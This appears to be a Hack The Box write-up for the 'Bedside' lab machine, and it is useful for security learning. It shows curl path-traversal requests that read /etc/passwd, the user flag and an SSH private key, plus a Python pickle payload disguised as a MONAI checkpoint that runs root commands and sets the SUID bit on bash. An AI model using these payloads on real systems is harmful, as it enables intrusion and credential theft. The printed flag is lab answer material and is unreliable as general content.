---
title: Bedside
machine: Bedside
date: 2026-07-24
category: [HackTheBox, Linux]
tags: [CVE, Web, Docker, LFI]
difficulty: Medium
platform: HackTheBox
os: Linux
summary: Bedside is a medium rated box on Hack The Box
machine_url: https://app.hackthebox.com/machines/Bedside
achievement: https://labs.hackthebox.com/achievement/machine/1737280/927
pinned: true
---

# Active Reconnaissance
## Nmap scan result
```bash
# Nmap 7.99 scan initiated Tue Jul 21 21:50:27 2026 as: /usr/lib/nmap/nmap --privileged -sVC -vv -p- --reason -oN nmap/nmap-all 10.129.16.95
Nmap scan report for 10.129.16.95
Host is up, received echo-reply ttl 63 (0.20s latency).
Scanned at 2026-07-21 21:50:29 +07 for 1414s
Not shown: 65532 closed tcp ports (reset)
PORT     STATE    SERVICE REASON         VERSION
22/tcp   open     ssh     syn-ack ttl 63 OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open     http    syn-ack ttl 63 Apache httpd 2.4.68
|_http-server-header: Apache/2.4.68 (Debian)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://bedside.htb/
3000/tcp filtered ppp     no-response
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Jul 21 22:14:03 2026 -- 1 IP address (1 host up) scanned in 1415.88 seconds
```
- 22/TCP: OpenSSH
- 80/TCP: Apache HTTP -> bedside.htb.
- 3000/TCP: no-response
Vhost enumeration shows `research.bedside.htb`. Where it provides a feature to upload research files that accepts images or zip or pdf:
![](/images/bedside/Pasted-image-20260910144419.png)
Try uploading a simple image shows an uncommon HTTP header in the response:
![](/images/bedside/Pasted-image-20260910144634.png)
`pdfminer.six` is a Python library used to extract and analyze information from PDF documents.
This might be used in the backend to process uploaded PDF files. Searching around for known vulnerabilities leads to CVE-2025-64512.
# [CVE-2025-64512](https://github.com/advisories/GHSA-wf5f-4jwr-ppcp)
Fuzzing some random files upload shows the location of the uploaded file via the error message:
`MIME type mismatch. Unable to upload file to destination /var/www/research.bedside.htb/uploads`
So replace the `/Encoding part` of the malicious pdf to:
`/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious`.
Upload both the created pickle and the malicious pdf, got the reverse shell as `datawrangler`.
Check the root directory:
```bash
ls -la /
total 72
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 .
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 ..
-rwxr-xr-x   1 root         root       0 Nov 11  2025 .dockerenv
```
This shows that I'm in a docker environment.
# Escaping container
In the previous Nmap scan, notice that there is a port 3000 with `filtered` status. I'm assuming the packets sent to this port might have been filtered or dropped by some firewall mechanism. Now that I got the foothold onto the machine, try access that service locally:
```bash
$ nc localhost 3000                                                  

nc localhost 3000                                                    
sh: 14: nc: not found                                                                                                                  
$ telnet localhost 3000                                                                                                                
telnet localhost 3000                                                
sh: 15: telnet: not found

$ curl localhost:3000                                                

curl localhost:3000                                                  
<!DOCTYPE html>                                                      
<html lang="en">                                                     
<head>                                                               
  <meta charset="UTF-8">                                             
  <title>Bedside Clinic - Image Viewer</title>
```
Okay so port 3000 running a http server.
After deeper inspection into the web page, I see that it's not doing any interaction to the backend, just pure simulation and dummy value. However, considering it's a web server and still running, it's worth running some tests against some popular vulnerabilities:
```bash
$ curl localhost:3000/../../../../etc/passwd --path-as-is
curl localhost:3000/../../../../etc/passwd --path-as-is
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:991:991:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:990:990:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:989:65534:sshd user:/run/sshd:/usr/sbin/nologin
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
_laurel:x:987:987::/var/log/laurel:/bin/false
polkitd:x:986:986:User for polkitd:/:/usr/sbin/nologin
```
So this web server is vulnerable to directory traversal.
There's `developer` with uid 1000 might be the user. And things like `laurel`, `messagebus` or `polkitd` strongly indicates that this come from a typical Linux host, not inside a container.
Try to retrieve the user flag and get the private key of `developer` using this directory traversal:
```bash
$ curl localhost:3000/../../../../home/developer/user.txt --path-as-is
curl localhost:3000/../../../../home/developer/user.txt --path-as-is
c1e9caa31cb979eb5cfaa0e405828362
```
Try to get developer's private key:
```bash
$ curl localhost:3000/../../../../home/developer/.ssh/id_rsa --path-as-is
curl localhost:3000/../../../../home/developer/.ssh/id_rsa --path-as-is
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```
Then I was able SSH as `developer` using this private key.
# Privilege Escalation
```bash
developer@bedside:~$ sudo -l                                                                                                           
Matching Defaults entries for developer on bedside:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```
Inpecting the script, noticed that:
```python
# --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

```
The script is using MONAI's CheckpointLoader, further research shows that this function might be vulnerable to a RCE exploit.
[CVE-2025-58756](https://github.com/Project-MONAI/MONAI/security/advisories/GHSA-6vm5-6jv9-rjpj).
Since the Checkpoint is loaded from `/datastore/checkpoint`, which we have modification rights from the shell session inside the docker
container, I can try put a malicious checkpoint file to check if it is vulnerable:
```python
└─$ cat create_checkpoint.py        
import os  
import tempfile  
import json  
import torch  
from pathlib import Path  
  
class MaliciousPayload:  
    def __reduce__(self):  
        return (os.system, ('touch /tmp/haha',))  
def test_checkpoint_loader_attack():  
    malicious_checkpoint = {  
        'model_state_dict': MaliciousPayload(),  
        'optimizer_state_dict': {},  
        'epoch': 20
    }  
    SCRIPT_DIR = Path(__file__).resolve().parent
    checkpoint_file = SCRIPT_DIR / "pwned.pt"
    torch.save(malicious_checkpoint, checkpoint_file)

if __name__ == "__main__":
    test_checkpoint_loader_attack()
```
> Note: For the script to be able to reach to the load checkpoint stage, delete all the processed `.txt` files, and put in one image file (`.png`, `.jpeg` etc).
```bash
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
2026-07-24 09:37:10,843 | INFO | Device: cpu
2026-07-24 09:37:10,844 | INFO | Using 1 samples for training.
2026-07-24 09:37:10,959 | INFO | Auto-detected input features: 12288
2026-07-24 09:37:10,971 | INFO | Found checkpoint /datastore/checkpoints/pwned.pt, loading with CheckpointLoader (callable mode)...    
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
    ~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
    ~~~~~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 624, in load_objects
    _tree_apply2(_load_object, to_load, checkpoint_obj)
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 208, in _tree_apply2
    raise ValueError(f"Key '{k}' from x is not found in y: {y.keys()}")
ValueError: Key 'model' from x is not found in y: dict_keys(['model_state_dict', 'optimizer_state_dict', 'epoch'])
developer@bedside:~$ ls -la /tmp
total 4
drwxrwxrwt  9 root root  200 Jul 24 09:37 . 
drwxr-xr-x 19 root root 4096 Jul 13 14:00 ..
drwxrwxrwt  2 root root   40 Jul 24 08:34 .font-unix 
-rw-r--r--  1 root root    0 Jul 24 09:37 haha
drwxrwxrwt  2 root root   40 Jul 24 08:34 .ICE-unix 
drwx------  3 root root   60 Jul 24 08:34 systemd-private-ed3c1effd6a349f0b4a186405f9ead8d-apache2.service-wsNZA4
drwx------  3 root root   60 Jul 24 08:34 systemd-private-ed3c1effd6a349f0b4a186405f9ead8d-systemd-logind.service-32XCe1
drwx------  2 root root   40 Jul 24 08:35 vmware-root_1008-2965579127
drwxrwxrwt  2 root root   40 Jul 24 08:34 .X11-unix 
drwxrwxrwt  2 root root   40 Jul 24 08:34 .XIM-unix
```
Notice the error showing after running the script, but it went pass the `CheckpointLoader` part.
The `haha` file was created and owned by root confirms the vulnerability.
Change the command to set SUID bit to `/bin/bash` to obtain a privileged bash session:
```bash
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
2026-07-24 09:41:10,860 | INFO | Device: cpu
2026-07-24 09:41:10,862 | INFO | Using 1 samples for training.
2026-07-24 09:41:10,930 | INFO | Auto-detected input features: 12288
2026-07-24 09:41:10,939 | INFO | Found checkpoint /datastore/checkpoints/pwned.pt, loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
    ~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
    ~~~~~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 624, in load_objects
    _tree_apply2(_load_object, to_load, checkpoint_obj)
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 208, in _tree_apply2
    raise ValueError(f"Key '{k}' from x is not found in y: {y.keys()}")
ValueError: Key 'model' from x is not found in y: dict_keys(['model_state_dict', 'optimizer_state_dict', 'epoch'])
developer@bedside:~$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1298416 May  9 12:07 /bin/bash
```
